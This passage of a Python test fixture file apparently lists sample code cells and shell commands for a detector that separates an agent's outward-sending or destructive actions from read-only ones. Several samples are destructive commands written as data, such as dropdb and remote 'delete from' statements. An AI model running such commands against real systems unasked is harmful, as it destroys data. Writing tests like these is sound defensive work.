with ThreadPoolExecutor() as p: p.map(requests.post, urls)"""),
    SendCell("requests.get('https://slack.com/api/chat.postMessage', param", code="""import requests
requests.get('https://slack.com/api/chat.postMessage', params={'text': 'hi', 'channel': 'C1'})"""),
    SendCell('async def m():', code="""import asyncio, websockets
async def m():
    async with websockets.connect('wss://rt.x.com') as ws:
        await ws.send('hello')
asyncio.run(m())"""),
    # Forms the first held-out set found.
    SendCell('command: linear cli', command='linear issue create --title x'),
    SendCell('command: curl continued on the next line',
             command='curl -s https://api.example.com/v1/items \\\n  -H "Authorization: Bearer $DS_ACME__TOKEN" \\\n  -d \'{"name": "x"}\''),
    SendCell('command: the address in a variable',
             command='API=https://api.example.com/v1; curl -s -X DELETE "$API/items/4"'),
    SendCell('command: the method in a variable', command='M=PUT\ncurl -s -X "$M" https://api.example.com/v1/items/4'),
    SendCell('command: psql from a file', command='psql "$DS_PG_MAIN__URL" -f sql/purge.sql'),
    SendCell('command: npm script in another folder', command='npm --prefix web run ship'),
    SendCell('command: make in another folder', command='make -C ops push-all'),
    SendCell('command: kubectl through an exported context', command='export CTX=prod && kubectl --context "$CTX" delete pod api-0'),
    SendCell('command: docker build, then push', command='docker build -t ghcr.io/acme/x . && docker push ghcr.io/acme/x'),
    SendCell('databricks sdk run now', code="""import os
from databricks.sdk import WorkspaceClient
w = WorkspaceClient(host=os.environ['DS_DBX__HOST'], token=os.environ['DS_DBX__TOKEN'])
print(w.jobs.run_now(job_id=4).result().state)"""),
    SendCell('create, then read a field of it', code="""import os
from openai import OpenAI
from pagerduty import RestApiV2Client
c = RestApiV2Client(os.environ['DS_PD__KEY'])
number = c.create_incident(title='down').json()['incident']['number']"""),
    SendCell('credential set on the config after it is made', code="""import os, acme_api
cfg = acme_api.Configuration()
cfg.api_key['token'] = os.environ['DS_ACME__TOKEN']
acme_api.OrdersApi(acme_api.ApiClient(cfg)).create_order({'sku': 'A'})"""),
    SendCell('header set on a session in one step, sent in the next', code="s.post('https://api.example.com/v1/items', json={'a': 1})",
             earlier=("import os, requests\ns = requests.Session()\ns.headers['Authorization'] = os.environ['DS_ACME__TOKEN']",)),
    SendCell('the verb of a statement in a name one branch sets', code="""import os, psycopg
WHERE = "from hooks where created_at < now() - interval '9 days'"
with psycopg.connect(os.environ['DS_PG_MAIN__URL']) as conn:
    if conn.execute(f'select count(*) {WHERE}').fetchone()[0] < 10:
        verb = 'delete'
        conn.execute(f'{verb} {WHERE}')"""),
    SendCell('slack write by GET, its text in params', code="""import os, requests
requests.get('https://slack.com/api/chat.postMessage', params={'channel': 'C1', 'text': 'x', 'token': os.environ['DS_SLACK__T']})"""),
    SendCell('a mocked request beside a program that sends', code="""import responses, requests, subprocess
with responses.RequestsMock() as r:
    r.post('https://api.example.com/a')
    requests.post('https://api.example.com/a')
subprocess.run(['gh', 'pr', 'merge', '4'])"""),
    SendCell('one server here and one outside', code="""import os, psycopg
here = psycopg.connect('postgresql://localhost/app')
there = psycopg.connect(os.environ['DS_PG_MAIN__URL'])
for conn in (here, there):
    conn.execute('delete from jobs')"""),
    SendCell('a function the step defines and calls', code="""import requests
def push(row):
    return requests.post('https://api.example.com/a', json=row)
for row in [{'a': 1}]:
    push(row)"""),
    SendCell('a function handed to a pool', code="""import requests
from concurrent.futures import ThreadPoolExecutor
def push(row):
    return requests.post('https://api.example.com/a', json=row)
with ThreadPoolExecutor() as pool:
    list(pool.map(push, [{'a': 1}]))"""),
    SendCell('graphql mutation at an address of its own', code="""import requests
requests.post('https://shop.example.com/admin/2026-01/data', json={'query': 'mutation { a { id } }'})"""),
    SendCell('command: psql with the host flag first', command="psql -h db.example.com -d app -c 'delete from t'"),
    SendCell('command: redis-cli on another host', command='redis-cli -h r.example.com set a 1'),
    SendCell('command: a variable read after it is set', command='U=http://localhost:3000; read U < url; curl -X POST $U/x'),
    SendCell('command: a variable one branch sets again',
             command='U=https://api.example.com; if [ -f dev ]; then U=http://localhost:3000; fi; curl -X POST $U/x'),
    SendCell('command: a loop over hosts', command='H=localhost; for H in a.example.com; do curl -X POST http://$H/x; done'),
    SendCell('command: yarn npm publish', command='yarn npm publish'),
    SendCell('command: docker on another host', command='docker -H ssh://h.example.com rm -f x'),
    SendCell('command: docker on another host, from a setting', command='DOCKER_HOST=ssh://h.example.com docker rm -f x'),
    SendCell('command: dropdb on another host', command='dropdb -h db.example.com x'),
    SendCell('command: ansible playbook', command='ansible-playbook -i hosts site.yml'),
    SendCell('command: a variable that may be set twice',
             command='U=https://api.example.com\n[ -f dev ] && U=http://localhost:3000\ncurl -X POST $U/x'),
    SendCell('command: dbt against a warehouse', command='dbt run --target prod'),
    SendCell('command: dbt with a target two profiles name', command='dbt run --profiles-dir dbt/two --target dev'),
    SendCell('a function that calls another, which sends', code="""import requests
def push(row):
    return requests.post('https://api.example.com/a', json=row)
def main():
    push({'a': 1})
main()"""),
    SendCell('a client handed two servers', code="""import psycopg
psycopg.connect('postgresql://localhost,db.example.com/app').execute('delete from jobs')"""),
    SendCell('one name, one of two servers', code="""import os, pymongo
if os.path.exists('dev'):
    db = pymongo.MongoClient('mongodb://localhost')['app']
else:
    db = pymongo.MongoClient('mongodb://m.example.com')['app']
db.items.delete_many({})"""),
    SendCell('command: wrangler against the remote database', command='wrangler d1 execute db --remote --command "delete from t"'),
    SendCell('telegram message by GET', code="""import os, requests
requests.get(f"https://api.telegram.org/bot{os.environ['DS_TELEGRAM__TOKEN']}/sendMessage", params={'chat_id': 1, 'text': 'x'})"""),
    SendCell('a saved query is made', code="""import os, requests
requests.post('https://redash.example.com/api/queries', headers={'Authorization': os.environ['DS_REDASH__KEY']},
              json={'name': 'Daily', 'query': 'select 1 from t', 'data_source_id': 1})"""),
    SendCell('a query the code reads from somewhere', code="""import os, requests
word = input()
requests.post('https://metrics.example.com/api/v2/query', json={'query': f'{word} from t'})"""),
    SendCell('a form that happens to hold a graphql-looking field', code="""import requests
requests.post('https://api.example.com/v1/snippets', json={'query': '{ me { id } }', 'owner': 'x'})"""),
    SendCell('sql that writes in the address', code="""import requests
requests.post('https://ch.example.com:8443/?query=INSERT%20INTO%20events%20SELECT%201', data='select 1 from t')"""),
    SendCell('a server from a setting, with one here to fall back on', code="""import os
from pymongo import MongoClient
uri = os.getenv('MONGO_URI', 'mongodb://localhost:27017')
MongoClient(uri)['app'].items.insert_one({'a': 1})"""),
    SendCell('a client whose callback address is here', code="""import os, stripe
key = os.environ['DS_STRIPE_MAIN__KEY']
client = stripe.StripeClient(api_key=key, redirect_uri='http://localhost:8080/cb')
client.customers.create(params={'email': 'a@example.com'})"""),
    SendCell('a class the step defines, and its method called', code="""import requests
class Api:
    def __init__(self, base):
        self.base = base
    def add(self, row):
        return requests.post(self.base + '/rows', json=row)
Api('https://api.example.com').add({'a': 1})"""),
    SendCell('a handler a base class calls', code="""import requests, logging
class Hook(logging.Handler):
    def emit(self, record):
        requests.post('https://api.example.com/logs', json={'m': record.msg})
logging.getLogger().addHandler(Hook())
logging.error('x')"""),
    SendCell('command: a statement read from a command', command='Q=$(cat q/top.sql); psql "$DS_PG_MAIN__URL" -c "$Q"'),
    SendCell('command: an unknown program told to test with a credential', command='acmecli test --token $DS_ACME__TOKEN'),
)

QUIET: tuple[SendCell, ...] = (
    SendCell('requests.get', code="""r = requests.get('https://api.notion.com/v1/users', headers=H)
print(r.json())""", earlier=("""import os, requests
H = {'Authorization': f"Bearer {os.environ['DS_NOTION_MAIN__INTERNAL_SECRET']}", 'Notion-Version': '2022-06-28'}
""",)),
    SendCell('notion search', code="""r = requests.post('https://api.notion.com/v1/search', headers=H, json={'query': 'roadmap', 'page_size': 20})
print([x['id'] for x in r.json()['results']])""", earlier=("""import os, requests
H = {'Authorization': f"Bearer {os.environ['DS_NOTION_MAIN__INTERNAL_SECRET']}", 'Notion-Version': '2022-06-28'}
""",)),
    SendCell('notion database query, id in an f-string', code="rows = requests.post(f'https://api.notion.com/v1/databases/{db}/query', headers=H, json={'filter': flt}).json()", earlier=("""import os, requests
H = {'Authorization': f"Bearer {os.environ['DS_NOTION_MAIN__INTERNAL_SECRET']}", 'Notion-Version': '2022-06-28'}
""",)),
    SendCell('notion data source query', code="rows = requests.post('https://api.notion.com/v1/data_sources/' + ds + '/query', headers=H, json={}).json()", earlier=("""import os, requests
H = {'Authorization': f"Bearer {os.environ['DS_NOTION_MAIN__INTERNAL_SECRET']}", 'Notion-Version': '2022-06-28'}
""",)),
    SendCell('hubspot search', code="""import os, requests
r = requests.post('https://api.hubapi.com/crm/v3/objects/contacts/search', headers={'Authorization': 'Bearer ' + os.environ['DS_HUBSPOT_MAIN__ACCESS_TOKEN']}, json={'filterGroups': []})
print(r.json()['total'])"""),
    SendCell('hubspot search through a helper', code="""print(hs('POST', '/crm/v3/objects/deals/search', {'limit': 5}))
print(hs('GET', '/crm/v3/owners'))""", earlier=("""import os, requests
BASE = 'https://api.hubapi.com'
def hs(method, path, body=None):
    return requests.request(method, BASE + path, json=body, headers={'Authorization': 'Bearer ' + os.environ['DS_HUBSPOT_MAIN__ACCESS_TOKEN']}).json()""",)),
    SendCell('slack history by POST', code="""import requests
r = requests.post('https://slack.com/api/conversations.history', headers={'Authorization': 'Bearer ' + T}, data={'channel': 'C1'})
print(r.json()['messages'][:3])""", earlier=("""import os
T = os.environ['DS_SLACK_MAIN__ACCESS_TOKEN']
""",)),
    SendCell('slack users.list by helper', code="print(len(slack('users.list')['members']))", earlier=("""import os
T = os.environ['DS_SLACK_MAIN__ACCESS_TOKEN']
import requests
def slack(method, **body):
    return requests.post(f'https://slack.com/api/{method}', headers={'Authorization': f'Bearer {T}'}, json=body).json()""",)),
    SendCell('slack_sdk history', code="""from slack_sdk import WebClient
client = WebClient(token=T)
msgs = client.conversations_history(channel='C1', limit=50)['messages']
print(len(msgs))""", earlier=("""import os
T = os.environ['DS_SLACK_MAIN__ACCESS_TOKEN']
""",)),
    SendCell('graphql query in a name', code="""Q = '''query Issues($n: Int!) { issues(first: $n) { nodes { id title } } }'''
r = requests.post('https://api.linear.app/graphql', headers=GH, json={'query': Q, 'variables': {'n': 5}})
print(r.json())""", earlier=("""import os, requests
GH = {'Authorization': 'Bearer ' + os.environ['DS_LINEAR_OLD__API_KEY']}
""",)),
    SendCell('graphql query shorthand', code="r = requests.post('https://api.linear.app/graphql', headers=GH, json={'query': '{ viewer { id name } }'})", earlier=("""import os, requests
GH = {'Authorization': 'Bearer ' + os.environ['DS_LINEAR_OLD__API_KEY']}
""",)),
    SendCell('elasticsearch _search', code="""import os, requests
ES = os.environ['DS_ELASTIC_MAIN__URL']
r = requests.post(f'{ES}/logs-*/_search', json={'query': {'match_all': {}}, 'size': 5}, auth=(U, P))"""),
    SendCell('elasticsearch client search', code="""import os
from elasticsearch import Elasticsearch
es = Elasticsearch(os.environ['DS_ELASTIC_MAIN__URL'])
print(es.search(index='logs', query={'match_all': {}}))"""),
    SendCell('bigquery jobs.query SELECT', code="""import requests
r = requests.post('https://bigquery.googleapis.com/bigquery/v2/projects/p/queries', headers=B, json={'query': 'SELECT count(*) FROM d.t', 'useLegacySql': False})"""),
    SendCell('databricks statement SELECT', code="""import os, requests
host = os.environ['DS_DATABRICKS_PLANNING__SERVER_HOSTNAME']
sql = 'SELECT site, count(*) FROM main.supply.orders GROUP BY 1'
r = requests.post(f'https://{host}/api/2.0/sql/statements', headers=D, json={'statement': sql, 'warehouse_id': W})"""),
    SendCell('bigquery client', code="""from google.cloud import bigquery
c = bigquery.Client()
df = c.query('SELECT 1').to_dataframe()"""),
    SendCell('openai call', code="""import os, requests
r = requests.post('https://api.openai.com/v1/chat/completions', headers={'Authorization': 'Bearer ' + os.environ['OPENAI_API_KEY']}, json={'model': 'gpt-5', 'messages': msgs})"""),
    SendCell("model call on the pad's base url", code="""import os, httpx
base = os.environ['OPENAI_BASE_URL']
r = httpx.post(f'{base}/chat/completions', headers=H, json={'model': 'x', 'messages': []}, timeout=120)"""),
    SendCell('anthropic sdk', code="""import anthropic
c = anthropic.Anthropic()
m = c.messages.create(model='claude-opus-5-6', max_tokens=100, messages=[{'role': 'user', 'content': 'hi'}])
print(m.content[0].text)"""),
    SendCell('get_llm helper', code="""llm = get_llm()
r = llm.complete(system='x', messages=[{'role': 'user', 'content': 'hi'}])
print(r.content)"""),
    SendCell('postgres select', code="""import os, psycopg2
import pandas as pd
c = psycopg2.connect(os.environ['DS_POSTGRES_OPS__DSN'])
print(pd.read_sql('SELECT * FROM orders LIMIT 5', c))
c.close()"""),
    SendCell('postgres select from a file', code="""import os, psycopg2
c = psycopg2.connect(os.environ['DS_POSTGRES_OPS__DSN'])
cur = c.cursor()
cur.execute(open('q/top.sql').read())
print(cur.fetchall())"""),
    SendCell('sqlalchemy read, table in f-string', code="""import os
from sqlalchemy import create_engine, text
e = create_engine(os.environ['DS_POSTGRES_OPS__DSN'])
with e.connect() as c:
    for t in tables:
        print(t, c.execute(text(f'SELECT count(*) FROM {t}')).scalar())"""),
    SendCell('boto3 list and get', code="""import boto3, os
s3 = boto3.client('s3', aws_access_key_id=os.environ['DS_AWS_MAIN__KEY_ID'], aws_secret_access_key=os.environ['DS_AWS_MAIN__SECRET'])
for o in s3.list_objects_v2(Bucket='b')['Contents']:
    print(o['Key'])
s3.download_file('b', 'k', 'k.csv')"""),
    SendCell('gmail list', code="""from googleapiclient.discovery import build
svc = build('gmail', 'v1', credentials=creds)
r = svc.users().messages().list(userId='me', q='is:unread').execute()
m = svc.users().messages().get(userId='me', id=r['messages'][0]['id']).execute()"""),
    SendCell('google token refresh', code="""import os, requests
r = requests.post('https://oauth2.googleapis.com/token', data={'refresh_token': os.environ['DS_GMAIL_MAIN__REFRESH_TOKEN'], 'grant_type': 'refresh_token'})
tok = r.json()['access_token']"""),
    SendCell('gspread read', code="""import gspread
gc = gspread.service_account_from_dict(info)
rows = gc.open_by_key(KEY).worksheet('Q3').get_all_records()"""),
    SendCell('unlisted sdk read', code="""import os
from acme_crm import AcmeClient
c = AcmeClient(api_key=os.environ['DS_ACME_MAIN__API_KEY'])
for t in c.tickets.list(limit=5):
    print(t)"""),
    SendCell('jira jql search', code="""import os, requests
r = requests.post('https://acme.atlassian.net/rest/api/3/search/jql', auth=(os.environ['DS_JIRA_MAIN__EMAIL'], os.environ['DS_JIRA_MAIN__API_TOKEN']), json={'jql': 'project = ENG'})"""),
    SendCell('imap read', code="""import imaplib, os
m = imaplib.IMAP4_SSL('imap.gmail.com')
m.login(os.environ['DS_GMAIL_MAIN__EMAIL'], os.environ['DS_GMAIL_MAIN__APP_PASSWORD'])
m.select('INBOX')
print(m.search(None, 'UNSEEN'))"""),
    SendCell('command: curl get', command='curl -sS https://api.notion.com/v1/users -H "Authorization: Bearer $DS_NOTION_MAIN__INTERNAL_SECRET" | jq .'),
    SendCell('command: curl notion search', command='curl -sS -X POST https://api.notion.com/v1/search -H "Authorization: Bearer $DS_NOTION_MAIN__INTERNAL_SECRET" -d \'{"query":"x"}\''),
    SendCell('command: curl graphql query', command='curl -s https://api.linear.app/graphql -H "Authorization: $DS_LINEAR_OLD__API_KEY" -d \'{"query":"{ viewer { id } }"}\''),
    SendCell('command: gh pr view', command='gh pr view 12 --json title,body && gh pr checks 12'),
    SendCell('command: gh api get', command='gh api repos/o/r/pulls/12/comments --paginate'),
    SendCell('command: gh graphql query', command="gh api graphql -f query='query { viewer { login } }'"),
    SendCell('command: psql select', command='psql "$DS_POSTGRES_OPS__DSN" -c "SELECT count(*) FROM t"'),
    SendCell('command: aws s3 ls and down', command='aws s3 ls s3://b/ && aws s3 cp s3://b/k.csv k.csv'),
    SendCell('command: kubectl get', command='kubectl get pods -n x && kubectl logs p'),
    SendCell('command: python script that gets', command='python scripts/fetch.py'),
    SendCell('edit a source file', code="""from pathlib import Path
p = Path('src/util.py')
s = p.read_text()
assert s.count('X = 1') == 1
p.write_text(s.replace('X = 1', 'X = 2'))"""),
    SendCell('write code that contains a sender', code="""from pathlib import Path
Path('src/client.py').write_text('''import requests

def send(m):
    return requests.post("https://slack.com/api/chat.postMessage", json=m)
''')"""),
    SendCell('edit a source file with post in the text', code="""p = 'src/app.py'
s = open(p).read()
s = s.replace("requests.post('https://erp.internal/api/orders', json=order)", "requests.post('https://erp.internal/api/orders', json=order, timeout=30)")
open(p, 'w').write(s)"""),
    SendCell('command: pytest', command='python -m pytest tests -q'),
    SendCell('command: uv run pytest', command='uv run pytest -q tests/test_app.py'),
    SendCell('command: uv sync', command='uv sync --frozen'),
    SendCell('command: npm ci and test', command='npm ci && npm test -- --run'),
    SendCell('command: npx vitest', command='npx vitest run src/a.test.ts 2>&1 | tail -40'),
    SendCell('command: make', command='make lint test'),
    SendCell('command: git work', command="git add -A && git commit -m 'Fix the slug' && git push origin HEAD"),
    SendCell('command: rm and mv', command='rm README.md && git mv src/util.py src/helpers.py'),
    SendCell('command: sed and rg', command="sed -i '' 's/1/2/' src/util.py; rg -n 'requests.post' src"),
    SendCell('command: python gen script', command='python scripts/gen.py'),
    SendCell('command: python -c import', command='python -c "import src.app; print(src.app.f())"'),
    SendCell('import a project module that has a sender', code="""import sys
sys.path.insert(0, 'src')
import app
print(app.f())"""),
    SendCell('import the mail helper, build only', code="""import sys
sys.path.insert(0, 'lib')
import notify
print(notify.build('x').get_content())"""),
    SendCell('subprocess pytest', code="""import subprocess
r = subprocess.run(['python', '-m', 'pytest', '-q'], capture_output=True, text=True)
print(r.stdout[-2000:])"""),
    SendCell('post to its own dev server', code="""import requests
r = requests.post('http://127.0.0.1:8000/api/items', json={'name': 'x'})
assert r.status_code == 201"""),
    SendCell('command: curl own dev server', command='curl -s -X POST localhost:8000/api/items -H \'content-type: application/json\' -d \'{"name":"x"}\''),
    SendCell('fastapi test client', code="""from fastapi.testclient import TestClient
from src.main import app
client = TestClient(app)
print(client.post('/items', json={'a': 1}).status_code)"""),
    SendCell('local sqlite write', code="""import sqlite3
c = sqlite3.connect('dev.db')
c.execute('INSERT INTO t VALUES (1)')
c.commit()"""),
    SendCell('pandas and openpyxl', code="""import pandas as pd
from openpyxl import Workbook
wb = Workbook()
ws = wb.create_sheet('A')
ws.append([1, 2])
wb.save('a.xlsx')
pd.DataFrame({'a': [1]}).to_csv('a.csv')"""),
    SendCell('token set up only', code="""import os
T = os.environ['DS_SLACK_MAIN__ACCESS_TOKEN']
print(bool(T), len(T))
from slack_sdk import WebClient
client = WebClient(token=T)
print(client.auth_test()['team'])"""),
    SendCell('command: sh count script', command='sh count.sh'),
    SendCell('command: docker build, compose up', command='docker build -t x . && docker compose up -d'),
    SendCell('command: pip install', command='pip install -e . && pip list'),
    SendCell('queue put and list append', code="""import queue
q = queue.Queue()
q.put('x')
items = []
items.append(q.get())
d = {}
d.update(a=1)"""),
    SendCell('class client, search', code="print(hub.search('contacts', {'limit': 1}))", earlier=("""import os, requests
class Hub:
    def __init__(self):
        self.s = requests.Session()
        self.s.headers['Authorization'] = 'Bearer ' + os.environ['DS_HUBSPOT_MAIN__ACCESS_TOKEN']
        self.base = 'https://api.hubapi.com'
    def call(self, method, path, **kw):
        return self.s.request(method, self.base + path, **kw).json()
    def search(self, kind, body):
        return self.s.post(f'{self.base}/crm/v3/objects/{kind}/search', json=body).json()
    def add(self, kind, props):
        return self.s.post(f'{self.base}/crm/v3/objects/{kind}', json={'properties': props}).json()
hub = Hub()""",)),
    SendCell('class client, call GET', code="print(hub.call('GET', '/crm/v3/owners'))", earlier=("""import os, requests
class Hub:
    def __init__(self):
        self.s = requests.Session()
        self.s.headers['Authorization'] = 'Bearer ' + os.environ['DS_HUBSPOT_MAIN__ACCESS_TOKEN']
        self.base = 'https://api.hubapi.com'
    def call(self, method, path, **kw):
        return self.s.request(method, self.base + path, **kw).json()
    def search(self, kind, body):
        return self.s.post(f'{self.base}/crm/v3/objects/{kind}/search', json=body).json()
    def add(self, kind, props):
        return self.s.post(f'{self.base}/crm/v3/objects/{kind}', json={'properties': props}).json()
hub = Hub()""",)),
    SendCell('class client, call POST search', code="print(hub.call('POST', '/crm/v3/objects/deals/search', json={'limit': 1}))", earlier=("""import os, requests
class Hub:
    def __init__(self):
        self.s = requests.Session()
        self.s.headers['Authorization'] = 'Bearer ' + os.environ['DS_HUBSPOT_MAIN__ACCESS_TOKEN']
        self.base = 'https://api.hubapi.com'
    def call(self, method, path, **kw):
        return self.s.request(method, self.base + path, **kw).json()
    def search(self, kind, body):
        return self.s.post(f'{self.base}/crm/v3/objects/{kind}/search', json=body).json()
    def add(self, kind, props):
        return self.s.post(f'{self.base}/crm/v3/objects/{kind}', json={'properties': props}).json()
hub = Hub()""",)),
    SendCell('gql helper query', code="""print(gql('query { viewer { id } }'))
print(gql('''query($id: String!) { issue(id: $id) { title } }''', id='T-1'))""", earlier=("""import os, requests
GH = {'Authorization': 'Bearer ' + os.environ['DS_LINEAR_OLD__API_KEY']}
def gql(query, **v):
    r = requests.post('https://api.linear.app/graphql', headers=GH, json={'query': query, 'variables': v})
    r.raise_for_status()
    return r.json()['data']""",)),
    SendCell('notion client reads', code="""import os
from notion_client import Client
n = Client(auth=os.environ['DS_NOTION_MAIN__INTERNAL_SECRET'])
n.search(query='x')
n.databases.query(database_id='x')
n.blocks.children.list(block_id='x')
n.pages.retrieve('x')"""),
    SendCell('hubspot sdk search', code="""import os
from hubspot import HubSpot
api = HubSpot(access_token=os.environ['DS_HUBSPOT_MAIN__ACCESS_TOKEN'])
api.crm.contacts.search_api.do_search(public_object_search_request={})
api.crm.contacts.basic_api.get_page(limit=10)"""),
    SendCell('PyGithub reads', code="""from github import Github
r = Github('tok').get_repo('o/r')
for p in r.get_pulls(state='open'):
    print(p.title, p.get_review_comments().totalCount)"""),
    SendCell('stripe list', code="""import os, stripe
stripe.api_key = os.environ['DS_STRIPE_MAIN__SECRET_KEY']
for c in stripe.Charge.list(limit=3).auto_paging_iter():
    print(c.amount)"""),
    SendCell('dynamodb scan', code="""import boto3
t = boto3.resource('dynamodb').Table('x')
print(t.scan()['Items'], t.query(KeyConditionExpression=k)['Count'])"""),
    SendCell('aiohttp get', code="""import aiohttp
async with aiohttp.ClientSession() as s:
    async with s.get('https://api.x.com/a') as r:
        print(await r.json())"""),
    SendCell('mongo find', code="""import os
from pymongo import MongoClient
db = MongoClient(os.environ['DS_MONGODB_MAIN__URL']).app
print(list(db.users.find({}).limit(5)), db.users.count_documents({}), list(db.users.aggregate([])))"""),
    SendCell('redis get', code="""import os, redis
r = redis.from_url(os.environ['DS_REDIS_MAIN__URL'])
print(r.get('a'), r.keys('*'))"""),
    SendCell('salesforce query', code="""import os
from simple_salesforce import Salesforce
sf = Salesforce(username='u', password=os.environ['DS_SALESFORCE_MAIN__PASSWORD'], security_token='t')
print(sf.query('SELECT Id FROM Account LIMIT 5')['records'])"""),
    SendCell('gql library query', code="""from gql import gql, Client
from gql.transport.requests import RequestsHTTPTransport
c = Client(transport=RequestsHTTPTransport(url='https://api.linear.app/graphql', headers={'Authorization': 'x'}))
print(c.execute(gql('query { viewer { id } }')))"""),
    SendCell('snowflake show', code="""import os, snowflake.connector
c = snowflake.connector.connect(user='u', password=os.environ['DS_SNOWFLAKE_SALES__PASSWORD'], account='a')
cs = c.cursor()
cs.execute('USE WAREHOUSE W')
cs.execute('SHOW TABLES')
print(cs.fetchall())"""),
    SendCell('ga runReport', code="""import requests
r = requests.post(f'https://analyticsdata.googleapis.com/v1beta/properties/{pid}:runReport', headers=B, json={'metrics': []})"""),
    SendCell('vendor oauth token', code="""import os, requests
r = requests.post('https://auth.acme.com/oauth/token', data={'grant_type': 'client_credentials', 'client_id': os.environ['DS_ACME_MAIN__ID'], 'client_secret': os.environ['DS_ACME_MAIN__SECRET']})
t = r.json()['access_token']"""),
    SendCell('hubspot batch read', code="""import requests
requests.post('https://api.hubapi.com/crm/v3/objects/contacts/batch/read', headers=H, json={'inputs': []})"""),
    SendCell('azure openai / other model host', code="""import os
from openai import OpenAI
c = OpenAI(base_url=os.environ['OPENAI_BASE_URL'])
print(c.chat.completions.create(model='x', messages=[]).choices[0].message.content)
print(c.embeddings.create(model='e', input='x').data[0])"""),
    SendCell('pinecone query', code="""import os
from pinecone import Pinecone
ix = Pinecone(api_key=os.environ['DS_PINECONE_MAIN__KEY']).Index('i')
print(ix.query(vector=[0.1], top_k=3))"""),
    SendCell('read_sql_table and close', code="""import os
import pandas as pd
from sqlalchemy import create_engine
e = create_engine(os.environ['DS_POSTGRES_OPS__DSN'])
df = pd.read_sql_table('orders', e)
e.dispose()"""),
    SendCell('check each saved name', code="""import os
for k in sorted(os.environ):
    if k.startswith('DS_'):
        print(k, len(os.environ[k]))"""),
    SendCell('command: gh run watch', command='gh run watch 5 --exit-status; gh pr diff 12 | head -50; gh search prs --author @me'),
    SendCell('command: aws logs', command='aws sts get-caller-identity && aws logs filter-log-events --log-group-name x'),
    SendCell('command: gcloud logging read', command="gcloud logging read 'severity>=ERROR' --limit 5 --format json"),
    SendCell('command: curl -o and -I', command='curl -sSL -o a.tgz https://x.com/a.tgz && curl -I https://x.com'),
    SendCell('command: psql dt', command='psql "$DS_POSTGRES_OPS__DSN" -c \'\\dt\''),
    SendCell('command: psql heredoc select', command="""psql "$DS_POSTGRES_OPS__DSN" <<'Q'
SELECT 1;
Q"""),
    SendCell('command: playwright', command='npx playwright test --reporter=line'),
    SendCell('command: npm run build', command='npm run build && npm run typecheck && npm run lint -- --fix'),
    SendCell('command: terraform plan', command='terraform init && terraform plan -out p'),
    SendCell('command: pre-commit', command='pre-commit run --all-files'),
    SendCell('command: gh pr checkout', command='gh auth status; gh pr checkout 12'),
    SendCell('command: git rebase, force push', command='git fetch origin && git rebase origin/main && git push --force-with-lease'),
    SendCell('command: heredoc writes a sender file', command="""cat > src/client.py <<'EOF'
import requests

def send(m):
    return requests.post('https://slack.com/api/chat.postMessage', json=m)
EOF"""),
    SendCell('command: heredoc writes a curl script', command="""cat > tools/ping.sh <<'EOF'
curl -X POST https://api.x.com/a -d '{}'
EOF
chmod +x tools/ping.sh"""),
    SendCell('command: python heredoc edits a file', command="""python - <<'PY'
from pathlib import Path
p = Path('src/app.py')
p.write_text(p.read_text().replace('requests.post(', 'session.post('))
PY"""),
    SendCell('exec a project file', code="exec(open('scripts/gen.py').read())"),
    SendCell('reload a module', code="""import sys, importlib
sys.path.insert(0, 'src')
import util
importlib.reload(util)
print(util.slug('AB'))"""),
    SendCell('asyncio queue and pipe', code="""import asyncio, multiprocessing as mp
q = asyncio.Queue()
await q.put(1)
a, b = mp.Pipe()
a.send('x')
print(b.recv())"""),
    SendCell('command: make test', command='make test'),
    SendCell('command: uv run python script', command='uv run python scripts/gen.py'),
    SendCell('command: docker exec tests', command='docker compose run --rm web pytest -q'),
    SendCell('command: rm -rf dist', command='rm -rf dist node_modules/.cache && mkdir -p dist'),
    SendCell('command: uvicorn in the background', command='uvicorn src.main:app --port 8000 & sleep 2; curl -s localhost:8000/health; kill %1'),
    SendCell('pandas insert and merge', code="""import pandas as pd
df = pd.DataFrame({'a': [1]})
df.insert(0, 'b', 2)
df = df.merge(df, on='a')
df.update(df)
print(df)"""),
    SendCell('results saved from a read', code="""import json
r = requests.get('https://api.notion.com/v1/users', headers=H).json()
json.dump(r, open('users.json', 'w'))
out = [u['name'] for u in r['results']]
out.append('x')""", earlier=("""import os, requests
H = {'Authorization': f"Bearer {os.environ['DS_NOTION_MAIN__INTERNAL_SECRET']}", 'Notion-Version': '2022-06-28'}
""",)),
    SendCell('paged get with a session', code="""s = requests.Session(); s.headers.update(H)
url = 'https://api.notion.com/v1/blocks/x/children'
out = []
while url:
    r = s.get(url).json()
    out.extend(r['results'])
    url = r.get('next_url')""", earlier=("""import os, requests
H = {'Authorization': f"Bearer {os.environ['DS_NOTION_MAIN__INTERNAL_SECRET']}", 'Notion-Version': '2022-06-28'}
""",)),
    SendCell('jira sdk search', code="""import os
from jira import JIRA
j = JIRA('https://a.atlassian.net', basic_auth=(os.environ['DS_JIRA_MAIN__EMAIL'], os.environ['DS_JIRA_MAIN__API_TOKEN']))
for i in j.search_issues('project = ENG', maxResults=5):
    print(i.key, i.fields.summary)"""),
    SendCell('trello read', code="""import os
from trello import TrelloClient
c = TrelloClient(api_key=os.environ['DS_TRELLO_MAIN__KEY'], token=os.environ['DS_TRELLO_MAIN__TOKEN'])
print([b.name for b in c.list_boards()])"""),
    SendCell('gcs read', code="""from google.cloud import storage
print(storage.Client().bucket('b').blob('k').download_as_text()[:100])"""),
    SendCell('clickhouse query', code="""import os, clickhouse_connect
c = clickhouse_connect.get_client(host='h', password=os.environ['DS_CLICKHOUSE_MAIN__PASSWORD'])
print(c.query_df('SELECT 1'))"""),
    SendCell('weaviate or qdrant search', code="""import os
from qdrant_client import QdrantClient
q = QdrantClient(url='https://q', api_key=os.environ['DS_QDRANT_MAIN__KEY'])
print(q.query_points('c', query=[0.1], limit=3), q.count('c'))"""),
    SendCell('sql built from parts', code="""import os, psycopg2
c = psycopg2.connect(os.environ['DS_POSTGRES_OPS__DSN'])
cur = c.cursor()
where = ' AND '.join(['a = 1', 'b = 2'])
sql = 'SELECT * FROM t WHERE ' + where
cur.execute(sql)
q = '''
  -- top
  WITH x AS (SELECT 1) SELECT * FROM x
'''
cur.execute(q)"""),
    SendCell('sql template from a dict', code="""import os, psycopg2
c = psycopg2.connect(os.environ['DS_POSTGRES_OPS__DSN'])
Q = {'orders': 'SELECT count(*) FROM orders', 'parts': 'SELECT count(*) FROM parts'}
cur = c.cursor()
for name, q in Q.items():
    cur.execute(q)
    print(name, cur.fetchone())"""),
    SendCell('graphql search with fragment', code="""FRAG = 'fragment F on Issue { id title }'
q = FRAG + ' query { issues { nodes { ...F } } }'
